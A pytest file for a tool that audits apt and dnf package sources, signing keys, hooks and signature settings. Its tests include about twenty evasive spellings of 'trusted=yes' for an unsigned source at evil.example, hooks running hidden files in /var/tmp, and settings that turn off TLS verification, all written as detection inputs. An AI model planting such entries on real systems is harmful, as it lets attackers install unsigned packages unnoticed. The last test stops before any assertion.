"""Package sources and signing keys: sources, keys, hooks and signature settings, from a stand-in root."""
from __future__ import annotations

import base64
import hashlib
import json
import os
import time


import struct

import pytest

from megalodon import package_sources as ps
from megalodon import response_engine as re_


def packet(tag, body):
    """A new-format OpenPGP packet."""
    length = len(body)
    if length < 192:
        header = bytes([length])
    elif length < 8384:
        length -= 192
        header = bytes([(length >> 8) + 192, length & 0xFF])
    else:
        header = b"\xff" + length.to_bytes(4, "big")
    return bytes([0xC0 | tag]) + header + body


def mpi(value, bits):
    return bits.to_bytes(2, "big") + value.to_bytes((bits + 7) // 8, "big")


def public_key(seed, *, bits=3072, algorithm=1, created=1_700_000_000):
    """A version 4 public key packet body. Not a usable key: only its packet shape matters here."""
    modulus = int.from_bytes(hashlib.sha512(seed.encode()).digest() * (bits // 512 + 1), "big") >> 7
    modulus = (modulus % (1 << bits)) | (1 << (bits - 1)) | 1
    return bytes([4]) + created.to_bytes(4, "big") + bytes([algorithm]) + mpi(modulus, bits) + mpi(65537, 17)


def keyring(*keys):
    """Binary keyring bytes and the fingerprints of its keys, for (seed, user ID, bits) triples."""
    data, fingerprints = b"", []
    for seed, uid, bits in keys:
        body = public_key(seed, bits=bits)
        data += packet(6, body) + packet(13, uid.encode())
        fingerprints.append(hashlib.sha1(b"\x99" + len(body).to_bytes(2, "big") + body).hexdigest().upper())
    return data, fingerprints


def armor(data):
    text = base64.b64encode(data).decode()
    lines = [text[i:i + 64] for i in range(0, len(text), 64)]
    return "-----BEGIN PGP PUBLIC KEY BLOCK-----\nComment: placeholder\n\n" + "\n".join(lines) + \
        "\n=AAAA\n-----END PGP PUBLIC KEY BLOCK-----\n"


VENDOR = """Types: deb
URIs: https://packages.vendor.example/debian
Suites: stable
Components: main
Signed-By: /etc/apt/keyrings/vendor.asc
"""


@pytest.fixture
def root(tmp_path, monkeypatch):
    # The account running the tests stands in for root: on CI it is an ordinary user.
    monkeypatch.setattr(ps, "TRUSTED_UID", os.getuid())
    monkeypatch.setattr(ps, "TRUSTED_GID", os.getgid())
    base = tmp_path / "root"
    for folder in ("etc/apt/sources.list.d", "etc/apt/apt.conf.d", "etc/apt/trusted.gpg.d", "etc/apt/keyrings",
                   "usr/share/keyrings"):
        (base / folder).mkdir(parents=True)
    for folder in [base, *base.rglob("*")]:
        os.chmod(folder, 0o755)
    archive, _ = keyring(("archive", "Distribution Archive Signing Key", 4096))
    (base / "etc/apt/trusted.gpg.d/distribution.gpg").write_bytes(archive)
    (base / "usr/share/keyrings/distribution.gpg").write_bytes(archive)
    vendor, _ = keyring(("vendor", "Vendor Release Key", 4096))
    (base / "etc/apt/keyrings/vendor.asc").write_text(armor(vendor))
    (base / "etc/apt/sources.list").write_text(
        "# the distribution\ndeb [signed-by=/usr/share/keyrings/distribution.gpg] http://mirror.example/debian "
        "stable main\n")
    (base / "etc/apt/sources.list.d/vendor.sources").write_text(VENDOR)
    (base / "etc/apt/apt.conf.d/70debconf").write_text(
        '// Pre-configure all packages\nDPkg::Pre-Install-Pkgs {"/usr/sbin/dpkg-preconfigure --apt || true";};\n')
    (base / "etc/apt/apt.conf.d/50vendor").write_text(
        'Acquire::AllowInsecureRepositories "0";\nAcquire::Check-Valid-Until "true";\nDPkg::Post-Invoke "";\n')
    for path in base.rglob("*"):
        if path.is_file():
            os.chmod(path, 0o644)
    return base


def rules(report):
    return sorted((f["severity"], f["rule_id"], f["subject"]) for f in report["findings"])


def test_keys_are_read_from_binary_and_armored_keyrings():
    data, fingerprints = keyring(("one", "First <one@example.org>", 4096), ("two", "Second", 1024))
    keys = ps.read_keys(data)
    assert [k["fingerprint"] for k in keys] == fingerprints
    assert [(k["algorithm"], k["bits"], k["uid"]) for k in keys] == [
        ("RSA", 4096, "First <one@example.org>"), ("RSA", 1024, "Second")]
    assert [k["fingerprint"] for k in ps.read_keys(armor(data).encode())] == fingerprints
    assert ps.weak(keys[1]) == "RSA 1024 bits" and ps.weak(keys[0]) is None
    # Old-format packets, as older gpg versions write them.
    body = public_key("old", bits=2048)
    old = bytes([0x99]) + len(body).to_bytes(2, "big") + body
    assert ps.read_keys(old)[0]["bits"] == 2048
    with pytest.raises(ValueError, match="keybox"):
        ps.read_keys(b"\x00\x00\x00\x20\x01\x01\x00\x00KBXf" + b"\x00" * 20)
    with pytest.raises(ValueError, match="not an OpenPGP keyring"):
        ps.read_keys(b"plain text, not a key")
    with pytest.raises(ValueError, match="truncated"):
        ps.read_keys(data[:40])


def test_apt_configuration_is_parsed_like_apt_config_dump():
    text = '''/* a block
    comment */
    APT::Get::AllowUnauthenticated "true"; // trailing comment
    # a comment line
    Acquire {
      https { Verify-Peer "false"; };
    };
    DPkg::Post-Invoke { "first"; "second"; };
    DPkg::Post-Invoke:: "third";
    #clear APT::Never
    '''
    assert ps.apt_options(text) == [
        ("apt::get::allowunauthenticated", "true"), ("acquire::https::verify-peer", "false"),
        ("dpkg::post-invoke", "first"), ("dpkg::post-invoke", "second"), ("dpkg::post-invoke::", "third")]


def test_a_clean_machine_has_no_findings_and_records_what_it_trusts(root, tmp_path):
    report = ps.baseline(tmp_path / "packages.json", root=str(root))
    assert report["findings"] == [] and report["gaps"] == []
    assert (report["sources"], report["keys"], report["hooks"], report["trusted_for_every_source"]) == (2, 2, 1, 1)
    assert oct((tmp_path / "packages.json").stat().st_mode & 0o777) == "0o600"
    assert ps.check(tmp_path / "packages.json")["findings"] == []
    with pytest.raises(ps.PackageSourcesError, match="exists"):
        ps.baseline(tmp_path / "packages.json", root=str(root))


def test_holes_already_there_are_reported_at_baseline(root, tmp_path):
    (root / "etc/apt/sources.list.d/local.list").write_text(
        "deb [trusted=yes] http://repo.internal.example/debian stable main\n"
        "deb [check-valid-until=yes allow-weak=no] https://ok.example/debian stable main\n")
    (root / "etc/apt/apt.conf.d/99unsafe").write_text(
        'APT::Get::AllowUnauthenticated "true";\nDPkg::Post-Invoke { "/tmp/placeholder-hook"; };\n')
    weak, _ = keyring(("legacy", "Legacy Key", 1024))
    (root / "etc/apt/trusted.gpg.d/legacy.gpg").write_bytes(weak)
    unused, _ = keyring(("retired", "Retired Key", 1024))
    (root / "usr/share/keyrings/retired-keys.gpg").write_bytes(unused)   # trusted by nothing: not reported
    (root / "etc/yum.repos.d").mkdir()
    (root / "etc/yum.repos.d/extra.repo").write_text(
        "[extra]\nname=Extra\nbaseurl=https://rpm.example/el9\ngpgcheck=0\n\n"
        "[signed]\nbaseurl=https://rpm.example/signed\ngpgcheck=1\ngpgkey=http://rpm.example/KEY\n\n"
        "[off]\nbaseurl=https://rpm.example/off\nenabled=0\ngpgcheck=0\n")
    os.chmod(root / "etc/apt/sources.list.d", 0o777)
    found = rules(ps.baseline(tmp_path / "packages.json", root=str(root)))
    weak_fp = ps.read_keys(weak)[0]["fingerprint"]
    assert found == [
        ("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/etc/apt/sources.list.d"),
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "apt-source:http://repo.internal.example/debian"),
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "apt:apt::get::allowunauthenticated"),
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "dnf-repo:extra"),
        ("HIGH", "PACKAGE_MANAGER_HOOK_SUSPICIOUS",
         "hook:" + next(h for h in ps.snapshot(root=str(root))["hooks"] if "99unsafe" in h)),
        ("HIGH", "PACKAGE_SIGNATURE_CHECK_WEAKENED", "dnf-repo:signed:gpgkey"),
        ("MEDIUM", "WEAK_SIGNING_KEY", f"weak-key:{weak_fp}"),
    ], "the disabled repository, the vendor's '0' and 'yes' settings and the unused weak key are not reported"


def test_dnf_sources_are_read_from_every_folder_dnf_reads(root, tmp_path):
    """dnf reads sources from /etc/yum/repos.d and /etc/distro.repos.d as well as /etc/yum.repos.d, or from the folders
    `reposdir` names in their place (libdnf 0.69's defaults; dnf 4.14 lists exactly these sources)."""
    def repo(folder, name):
        (root / folder).mkdir(parents=True, exist_ok=True)
        (root / folder / f"{name}.repo").write_text(f"[{name}]\nbaseurl=http://rpm.example/{name}\ngpgcheck=0\n")
    (root / "etc/dnf").mkdir()
    (root / "etc/dnf/dnf.conf").write_text("[main]\ngpgcheck=1\n")
    for folder, name in (("etc/yum.repos.d", "one"), ("etc/yum/repos.d", "two"), ("etc/distro.repos.d", "three"),
                         ("srv/repos", "four")):
        repo(folder, name)
    os.chmod(root / "srv/repos", 0o777)
    found = rules(ps.baseline(tmp_path / "packages.json", root=str(root)))
    assert found == [("CRITICAL", "PACKAGE_SIGNATURES_OFF", f"dnf-repo:{name}") for name in ("one", "three", "two")]
    (root / "etc/dnf/dnf.conf").write_text("[main]\ngpgcheck=1\nreposdir=/srv/repos, /etc/yum.repos.d\n")
    found = rules(ps.baseline(tmp_path / "packages.json", root=str(root), replace=True))
    assert found == [("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/srv/repos"),
                     ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "dnf-repo:four"),
                     ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "dnf-repo:one")], "only the folders reposdir names"


def test_a_reposdir_pattern_and_dnf_variables_are_read_as_dnf_reads_them(root, tmp_path):
    """dnf 4.14 expands a `reposdir` pattern as `glob` does, and puts the variables in /etc/yum/vars and /etc/dnf/vars
    (the latter's winning) into a source's settings before reading them; a name it does not know stays as written, and
    is then passed over. dnf 4.14 checks signatures for exactly `ok`, and enables all of these sources but `off`."""
    for folder in ("etc/yum.repos.d", "etc/yum.repos.x", "etc/dnf/vars", "etc/yum/vars"):
        (root / folder).mkdir(parents=True)
    (root / "etc/dnf/dnf.conf").write_text("[main]\nreposdir=/etc/yum.repos.*\n")
    (root / "etc/yum/vars/checks").write_text("0\n")
    (root / "etc/dnf/vars/checks").write_text("1\n")
    (root / "etc/dnf/vars/no").write_text("0\n")
    (root / "etc/yum.repos.d/v.repo").write_text("".join(
        f"[{name}]\nbaseurl=http://rpm.example/{name}\n{settings}\n\n" for name, settings in (
            ("ok", "gpgcheck=$checks"), ("braced", "gpgcheck=${no}"), ("unknown", "gpgcheck=$nosuch"),
            ("longer", "gpgcheck=$checksx"), ("off", "enabled=$no\ngpgcheck=0"))))
    (root / "etc/yum.repos.x/x.repo").write_text("[x]\nbaseurl=http://rpm.example/x\ngpgcheck=0\n")
    os.chmod(root / "etc/dnf/vars/checks", 0o666)
    found = rules(ps.baseline(tmp_path / "packages.json", root=str(root)))
    assert found == [("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/etc/dnf/vars/checks")] + [
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", f"dnf-repo:{name}") for name in ("braced", "longer", "unknown", "x")]


@pytest.mark.parametrize("main, unchecked", [
    ("gpgcheck=1", ["dnf-repo:en2", "dnf-repo:enoff", "dnf-repo:enup", "dnf-repo:yesno"]),
    ("", ["dnf-repo:cased", "dnf-repo:en2", "dnf-repo:enoff", "dnf-repo:enup", "dnf-repo:odd", "dnf-repo:yesno"]),
])
def test_dnf_settings_are_read_as_dnf_reads_them(root, tmp_path, main, unchecked):
    """dnf's keys are case-sensitive, and a yes or no it cannot read is passed over, as if not set: dnf 4.14 enables
    all of these sources, and checks signatures for exactly those not listed as unchecked."""
    (root / "etc/dnf").mkdir()
    (root / "etc/dnf/dnf.conf").write_text(f"[main]\n{main}\n")
    (root / "etc/yum.repos.d").mkdir()
    (root / "etc/yum.repos.d/odd.repo").write_text("".join(
        f"[{name}]\nbaseurl=http://rpm.example/{name}\n{settings}\n\n" for name, settings in (
            ("en2", "enabled=2\ngpgcheck=0"), ("enoff", "enabled = disabled\ngpgcheck=0"),
            ("enup", "ENABLED=0\ngpgcheck=0"), ("odd", "gpgcheck=2"), ("cased", "GPGCHECK=0"),
            ("yesno", "gpgcheck = No"), ("off", "enabled=Off\ngpgcheck=0"))))
    found = rules(ps.baseline(tmp_path / "packages.json", root=str(root)))
    assert found == [("CRITICAL", "PACKAGE_SIGNATURES_OFF", subject) for subject in unchecked]

def test_dnf5_reads_pkg_gpgcheck_as_gpgcheck_and_dnf_4_does_not(root, tmp_path):
    (root / "etc/yum.repos.d").mkdir()
    (root / "etc/yum.repos.d/fedora.repo").write_text(
        "[fedora]\nbaseurl=https://rpm.example/fedora\ngpgcheck=1\npkg_gpgcheck=0\n\n"
        "[updates]\nbaseurl=https://rpm.example/updates\npkg_gpgcheck=0\ngpgcheck=1\n\n"
        "[local]\nbaseurl=https://rpm.example/local\ngpgcheck=1\npkg_gpgcheck=maybe\n\n"
        "[extra]\nbaseurl=https://rpm.example/extra\n")
    (root / "etc/dnf").mkdir()
    (root / "etc/dnf/dnf.conf").write_text("[main]\ngpgcheck=1\npkg_gpgcheck=0\n")
    # dnf 4 knows no pkg_gpgcheck: [main] and each source check signatures.
    assert rules(ps.baseline(tmp_path / "dnf4.json", root=str(root))) == []
    (root / "usr/bin").mkdir(parents=True)
    (root / "usr/bin/dnf5").write_text("")
    report = ps.baseline(tmp_path / "dnf5.json", root=str(root))
    assert rules(report) == [
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "dnf-repo:extra"),
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "dnf-repo:fedora"),
        ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "dnf:gpgcheck"),
    ], "the later of the two names wins, and a value that is not a yes or no is passed over"
    details = {f["subject"]: f["detail"] for f in report["findings"]}
    assert "pkg_gpgcheck=0" in details["dnf-repo:fedora"] and "pkg_gpgcheck=0" in details["dnf:gpgcheck"]
    assert "pkg_gpgcheck=0" in details["dnf-repo:extra"], "a source that sets neither takes [main]'s"


@pytest.mark.parametrize("version, libdnf, reported", [
    ((5, 2, 7, 0), False, dict(alias_on=None, alias_off="pkg_gpgcheck=0", not_yes_or_no="gpgcheck=0", neither=None)),
    ((5, 2, 6, 0), False, dict(alias_on="gpgcheck=0", alias_off=None, not_yes_or_no="gpgcheck=0", neither=None)),
    (None, False, dict(alias_on="gpgcheck=0", alias_off="pkg_gpgcheck=0", not_yes_or_no="gpgcheck=0", neither=None)),
    ((5, 2, 8, 1), True, dict(alias_on="gpgcheck=0", alias_off="pkg_gpgcheck=0", not_yes_or_no="gpgcheck=0",
                              neither=None)),
])
def test_pkg_gpgcheck_counts_only_for_a_dnf5_that_reads_it(root, tmp_path, monkeypatch, version, libdnf, reported):
    """dnf5 takes `pkg_gpgcheck` from 5.2.7; dnf 4 and libdnf (PackageKit, microdnf) never do. A source is reported
    when any program on the machine that reads it would not check, and `enable`/`disable` are no yes or no to dnf."""
    monkeypatch.setattr(ps, "_libdnf5_version", lambda root, runner: version)
    (root / "usr/bin").mkdir(parents=True)
    (root / "usr/bin/dnf5").write_text("")
    if libdnf:
        (root / "usr/lib64").mkdir(parents=True)
        (root / "usr/lib64/libdnf.so.2").write_text("")
    (root / "etc/yum.repos.d").mkdir()
    (root / "etc/yum.repos.d/test.repo").write_text(
        "[alias_on]\nbaseurl=https://rpm.example/a\ngpgcheck=0\npkg_gpgcheck=1\n\n"
        "[alias_off]\nbaseurl=https://rpm.example/b\ngpgcheck=1\npkg_gpgcheck=0\n\n"
        "[not_yes_or_no]\nbaseurl=https://rpm.example/c\ngpgcheck=0\npkg_gpgcheck=enable\n\n"
        "[neither]\nbaseurl=https://rpm.example/d\ngpgcheck=1\npkg_gpgcheck=Disable\n")
    report = ps.baseline(tmp_path / "dnf.json", root=str(root))
    said = {f["subject"]: f["detail"].split(" has ", 1)[1] for f in report["findings"]
            if f["rule_id"] == "PACKAGE_SIGNATURES_OFF"}
    assert {name: said.get(f"dnf-repo:{name}") for name in reported} == reported


@pytest.mark.parametrize("root_path, output, version", [
    ("/", "5.2.7.0\n", (5, 2, 7, 0)),
    ("/", "5.2.8.1\n5.2.6.0\n", (5, 2, 6, 0)),               # two architectures: the older one counts
    ("/", "package libdnf5 is not installed\n", None),
    ("/", "", None),
    ("/srv/image", "5.2.7.0\n", None),                      # rpm is only asked about the running system
])
def test_libdnf5_version_is_asked_of_rpm(root_path, output, version):
    asked = []

    def runner(argv):
        asked.append(argv)
        return output
    assert ps._libdnf5_version(root_path, runner) == version
    assert asked == ([["rpm", "-q", "libdnf5", "--qf", "%{VERSION}\n"]] if root_path == "/" else [])


def test_libdnf5_version_is_not_known_when_rpm_cannot_run():
    def runner(argv):
        raise FileNotFoundError("rpm")
    assert ps._libdnf5_version("/", runner) is None


def test_a_package_folder_others_could_change_that_everyone_now_can_is_reported(root, tmp_path, monkeypatch):
    # The account's own group stands in for another one that may change the folder.
    monkeypatch.setattr(ps, "TRUSTED_GID", os.getgid() + 1)
    os.chmod(root / "etc/apt/sources.list.d", 0o775)
    manifest = tmp_path / "packages.json"
    assert rules(ps.baseline(manifest, root=str(root))) == [
        ("HIGH", "PACKAGE_CONFIG_WRITABLE", "file:/etc/apt/sources.list.d")], "reported at baseline time, as before"
    assert ps.check(manifest, root=str(root))["findings"] == []
    os.chmod(root / "etc/apt/sources.list.d", 0o777)          # now anyone can add a source
    report = ps.check(manifest, root=str(root))
    assert rules(report) == [("CRITICAL", "PACKAGE_CONFIG_WRITABLE", "file:/etc/apt/sources.list.d")]
    assert f"everyone (before: group {os.getgid()})" in report["findings"][0]["detail"]
    os.chmod(root / "etc/apt/sources.list.d", 0o775)
    assert ps.check(manifest, root=str(root))["findings"] == []


def test_keys_sources_and_hooks_added_or_redirected(root, tmp_path):
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    # A key apt trusts for every source, and one that no source names yet.
    everywhere, (everywhere_fp,) = keyring(("intruder", "Placeholder Key", 4096))
    (root / "etc/apt/trusted.gpg.d/placeholder.asc").write_text(armor(everywhere))
    spare, (spare_fp,) = keyring(("spare", "Spare Key", 4096))
    (root / "usr/share/keyrings/spare.gpg").write_bytes(spare)
    # The distribution mirror moves; the vendor source trusts another key; a new source and hooks appear.
    (root / "etc/apt/sources.list").write_text(
        "deb [signed-by=/usr/share/keyrings/distribution.gpg] http://other-mirror.example/debian stable main\n")
    (root / "etc/apt/sources.list.d/vendor.sources").write_text(
        VENDOR.replace("/etc/apt/keyrings/vendor.asc", "/usr/share/keyrings/spare.gpg"))
    (root / "etc/apt/sources.list.d/new.list").write_text("deb https://new.example/debian stable main\n")
    (root / "etc/apt/apt.conf.d/80hooks").write_text(
        'APT::Update::Pre-Invoke { "/usr/local/bin/refresh-placeholder"; };\n'
        'DPkg::Post-Invoke:: "/var/tmp/placeholder";\n'
        'Acquire::https::mirror.example::Verify-Peer "false";\n')
    report = ps.check(manifest)
    hooks = {h["command"]: f"hook:{k}" for k, h in ps.snapshot(root=str(root))["hooks"].items()}
    assert rules(report) == sorted([
        ("CRITICAL", "PACKAGE_MANAGER_HOOK_ADDED", hooks["/var/tmp/placeholder"]),
        ("HIGH", "PACKAGE_MANAGER_HOOK_ADDED", hooks["/usr/local/bin/refresh-placeholder"]),
        ("HIGH", "PACKAGE_SOURCE_CHANGED", "source:apt deb https://packages.vendor.example/debian stable"),
        ("HIGH", "PACKAGE_SOURCE_REDIRECTED", "source:apt deb http://other-mirror.example/debian stable"),
        ("HIGH", "SIGNING_KEY_ADDED", f"key:{everywhere_fp}"),
        ("HIGH", "SIGNING_KEY_ADDED", f"key:{spare_fp}"),
        ("MEDIUM", "PACKAGE_SOURCE_ADDED", "source:apt deb https://new.example/debian stable"),
        ("MEDIUM", "PACKAGE_TRANSPORT_WEAKENED", "apt:acquire::https::verify-peer:mirror.example"),
    ])
    redirected = next(f for f in report["findings"] if f["rule_id"] == "PACKAGE_SOURCE_REDIRECTED")
    assert "http://mirror.example/debian → http://other-mirror.example/debian" in redirected["detail"]
    added = {f["fingerprint"]: f["detail"] for f in report["findings"] if f["rule_id"] == "SIGNING_KEY_ADDED"}
    assert "trusted for every source" in added[everywhere_fp] and "vendor.example" in added[spare_fp]
    assert report["removed"]["sources"] == ["apt deb http://mirror.example/debian stable"]
    assert ps.accept(manifest)["action"] == "accept" and ps.check(manifest)["findings"] == []


@pytest.mark.parametrize("line", [
    'APT::Install::Pre-Invoke:: "/var/tmp/.h";',
    'APT::Install::Post-Invoke-Success { "/var/tmp/.h"; };',
    'AptCli::Hooks::Upgrade:: "/var/tmp/.h";',
    'AptCli::Hooks { Install { "/var/tmp/.h"; }; };',
    'AptCli::Hooks::Search:: "/var/tmp/.h";',
    'APT::Update::Post-Invoke-Stats:: "/var/tmp/.h";',
    'Acquire::http::ProxyAutoDetect "/var/tmp/.h";',
    'Acquire::https::ProxyAutoDetect "/var/tmp/.h";',
])
def test_every_apt_hook_apt_runs_a_command_from_is_a_hook(root, tmp_path, line):
    """apt 2.8 runs each of these as a command: the apt command around installs and upgrades and for each action's
    hooks, the update statistics hook, and the proxy command under its older name. None was read as a hook."""
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    (root / "etc/apt/apt.conf.d/80hooks").write_text(line + "\n")
    report = ps.check(manifest)
    assert [(f["severity"], f["rule_id"]) for f in report["findings"]] == [("CRITICAL", "PACKAGE_MANAGER_HOOK_ADDED")]
    assert "/var/tmp/.h" in report["findings"][0]["detail"]


def test_a_key_moved_to_where_apt_trusts_it_for_everything(root, tmp_path):
    manifest = tmp_path / "packages.json"
    ps.baseline(manifest, root=str(root))
    vendor = (root / "etc/apt/keyrings/vendor.asc").read_text()
    (root / "etc/apt/trusted.gpg.d/vendor.asc").write_text(vendor)
    found = rules(ps.check(manifest))
    assert [r[:2] for r in found] == [("HIGH", "SIGNING_KEY_ADDED")]
    assert "now trusted for every source" in ps.check(manifest)["findings"][0]["detail"]


def test_inline_keys_and_unreadable_keyrings(root, tmp_path):
    data, (fingerprint,) = keyring(("inline", "Inline Key", 4096))
    inline = "\n".join(" " + (line or ".") for line in armor(data).splitlines())
    (root / "etc/apt/sources.list.d/inline.sources").write_text(
        "Types: deb\nURIs: https://inline.example/debian\nSuites: stable\nComponents: main\nSigned-By:\n"
        + inline + "\n\nTypes: deb\nURIs: https://disabled.example/debian\nSuites: stable\nEnabled: no\n")
    (root / "usr/share/keyrings/broken.gpg").write_bytes(b"not a keyring")
    state = ps.snapshot(root=str(root))
    assert state["keys"][fingerprint]["files"] == ["/etc/apt/sources.list.d/inline.sources (inline)"]
    assert state["sources"]["apt deb https://inline.example/debian stable"]["keys"] == [fingerprint]
    assert not any("disabled.example" in s for s in state["sources"])
    assert state["gaps"] == ["/usr/share/keyrings/broken.gpg: not an OpenPGP keyring"]


TRUSTED_AS_APT_READS_IT = {
    "after-options-form-feed": ("x.list", "deb [trusted=yes]\fhttp://evil.example/ stable main\n"),
    "after-type-vertical-tab": ("x.list", "deb\v[trusted=yes] http://evil.example/ stable main\n"),
    "form-feeds-in-options": ("x.list", "deb [\ftrusted=yes\f] http://evil.example/ stable main\n"),
    "percent-encoded": ("x.list", "deb [trusted=%79es] http://evil.example/ stable main\n"),
    "quoted": ("x.list", 'deb [trusted="yes"] http://evil.example/ stable main\n'),
    "with": ("x.list", "deb [trusted=with] http://evil.example/ stable main\n"),
    "hexadecimal": ("x.list", "deb [trusted=0x1] http://evil.example/ stable main\n"),
    "hash-inside-options": ("x.list", "deb [note=#x trusted=yes] http://evil.example/ stable main\n"),
    "stanza-form-feed-line": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                              "Components: main\n\f\nTrusted: yes\n"),
    "stanza-space-line": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                          "Components: main\n \nTrusted: yes\n"),
    "stanza-form-feed-value": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                               "Components: main\nTrusted:\fyes\n"),
    "stanza-value-on-next-line": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                                  "Components: main\nTrusted:\n yes\n"),
    "stanza-blank-continuation": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                                  "Components: main\nTrusted: yes\n \t\n"),
    "stanza-enabled-empty": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                             "Components: main\nTrusted: yes\nEnabled:\n"),
    "stanza-enabled-no-after-tab": ("x.sources", "Types: deb\nURIs: http://evil.example/\nSuites: stable\n"
                                    "Components: main\nTrusted: yes\nEnabled:\n\tno\n"),
    "past-32-bits": ("x.list", "deb [trusted=4294967297] http://evil.example/ stable main\n"),
    "past-32-bits-hex": ("x.list", "deb [trusted=0x100000001] http://evil.example/ stable main\n"),
    "negative-past-32-bits": ("x.list", "deb [trusted=-4294967295] http://evil.example/ stable main\n"),
    "long-zeros": ("x.list", "deb [trusted=" + "0" * 4500 + "1] http://evil.example/ stable main\n"),
    "encoded-bracket-then-space": ("x.list", "deb [trusted=yes%5d ] http://evil.example/ stable main\n"),
    "encoded-bracket-last": ("x.list", "deb [trusted=yes note=%5d] http://evil.example/ stable main\n"),
    "bracket-word-after-options": ("x.list", "deb [trusted=yes] ] http://evil.example/ stable main\n"),
}


@pytest.mark.parametrize("name", sorted(TRUSTED_AS_APT_READS_IT))
def test_a_source_apt_trusts_without_a_signature_is_reported_however_it_is_written(root, tmp_path, name):
    """apt 2.8.3 took an unsigned file: repository as trusted from each of these, but the check read none of them:
    a line was split at a form feed, a # inside [...] was taken for a comment, an option's quotes and %XX were
    kept, `with` and `0x1` were not yes, and a stanza was split at a line of white space."""
    file, text = TRUSTED_AS_APT_READS_IT[name]
    (root / "etc/apt/sources.list.d" / file).write_text(text)
    assert ("CRITICAL", "PACKAGE_SIGNATURES_OFF", "apt-source:http://evil.example/") in rules(
        ps.baseline(tmp_path / "packages.json", root=str(root)))


@pytest.mark.parametrize("text", [
    "deb [trusted=yes]\nhttp://evil.example/ stable main\n",           # a newline does end the line
    "deb http://evil.example/ stable main # [trusted=yes]\n",          # a # outside [...] starts a comment
    "deb [trusted=no] http://evil.example/ stable main\n",
    "deb [trusted=0x0] http://evil.example/ stable main\n",
    "deb [trusted=maybe] http://evil.example/ stable main\n",           # neither: apt reads it as no
    "x\0deb [trusted=yes] http://evil.example/ stable main\n",         # apt reads a line up to a NUL
    pytest.param("deb [trusted=" + "1" * 4500 + "] http://evil.example/ stable main\n", id="past-a-long"),
    "deb [trusted=18446744073709551617] http://evil.example/ stable main\n",
    "deb [note=%5d trusted=yes] http://evil.example/ stable main\n",   # refused: note= has no value
    "deb [note=x%5d trusted=yes] http://evil.example/ stable main\n",  # refused: no literal ] to step back to
    "deb [trusted=yes%5d note=x] http://evil.example/ stable main\n",
])
def test_what_apt_does_not_read_as_trusted_is_not_reported(root, tmp_path, text):
    (root / "etc/apt/sources.list.d/x.list").write_text(text)
    assert "PACKAGE_SIGNATURES_OFF" not in [rule for _, rule, _ in rules(
        ps.baseline(tmp_path / "packages.json", root=str(root)))]


@pytest.mark.parametrize("enabled", ["\n no", "no\n \n", "4294967296", "-99999999999999999999",
                                     "-9223372036854775808"])
def test_a_stanza_apt_turns_off_is_not_reported(root, tmp_path, enabled):
    """apt 2.8.3 read no source from each: the no on the next line, after a blank continuation line, and numbers
    whose low 32 bits are 0 once apt keeps strtol's long in an int (LONG_MIN for one too small)."""
    (root / "etc/apt/sources.list.d/x.sources").write_text(
        f"Types: deb\nURIs: http://evil.example/\nSuites: stable\nComponents: main\nTrusted: yes\nEnabled: {enabled}\n")
    assert "PACKAGE_SIGNATURES_OFF" not in [rule for _, rule, _ in rules(
        ps.baseline(tmp_path / "packages.json", root=str(root)))]


@pytest.mark.parametrize("trusted", ["\n\tyes", "\n\fyes", "\n \n\tyes"])
def test_a_stanza_value_after_a_line_that_starts_with_a_tab_is_not_yes(root, tmp_path, trusted):
    """apt's tag file skips the white space after the colon across a line's end only where a space follows it."""
    (root / "etc/apt/sources.list.d/x.sources").write_text(
        f"Types: deb\nURIs: http://evil.example/\nSuites: stable\nComponents: main\nTrusted:{trusted}\n")
    assert "PACKAGE_SIGNATURES_OFF" not in [rule for _, rule, _ in rules(
        ps.baseline(tmp_path / "packages.json", root=str(root)))]


def test_apt_reads_yes_and_no_as_its_string_to_bool_does():
    for value in ("1", "01", "0x1", "+1", "yes", "TRUE", "with", "On", "enable", "4294967297", "0x100000001",
                  "-4294967295", "0" * 4500 + "1"):
        assert ps._apt_bool(value, None) is True, value[:20]
    for value in ("0", "00", "0x0", "-0", "no", "False", "without", "off", "DISABLE", "", "4294967296",
                  "-9223372036854775808", "-99999999999999999999", "-" + "9" * 4500):
        assert ps._apt_bool(value, None) is False, value[:20]
    for value in ("2", "-1", "0x", "maybe", "1 ", "+", " ", "9223372036854775807", "18446744073709551617",
                  "1" * 4500, "0x" + "f" * 4500):
        assert ps._apt_bool(value, None) is None, value[:20]


@pytest.mark.parametrize(("setting", "value", "weak"), [
    ("APT::Get::AllowUnauthenticated", "with", True),
    ("APT::Get::AllowUnauthenticated", "0x1", True),
    ("Acquire::AllowInsecureRepositories", "01", True),
    ("Acquire::AllowWeakRepositories", "+1", True),
    ("Acquire::https::Verify-Peer", "without", True),
    ("Acquire::https::Verify-Host", "0x0", True),
    ("Acquire::https::mirror.example::Verify-Peer", "00", True),
    ("Acquire::Check-Valid-Until", "-0", True),
    ("APT::Get::AllowUnauthenticated", "yes ", False),
    ("APT::Get::AllowUnauthenticated", "2", False),
    ("Acquire::https::Verify-Peer", "no ", False),
    ("Acquire::Check-Valid-Until", "maybe", False),
    ("Acquire::https::Verify-Peer", "", False),
    ("Acquire::Check-Valid-Until", "", False),
    ("APT::Get::AllowUnauthenticated", "", False),
])
def test_apt_settings_are_yes_or_no_as_apt_reads_them(root, tmp_path, setting, value, weak):
    """apt reads these with StringToBool: a value that is neither is the setting's default, on for a check."""
    (root / "etc/apt/apt.conf.d/99local").write_text(f'{setting} "{value}";\n')
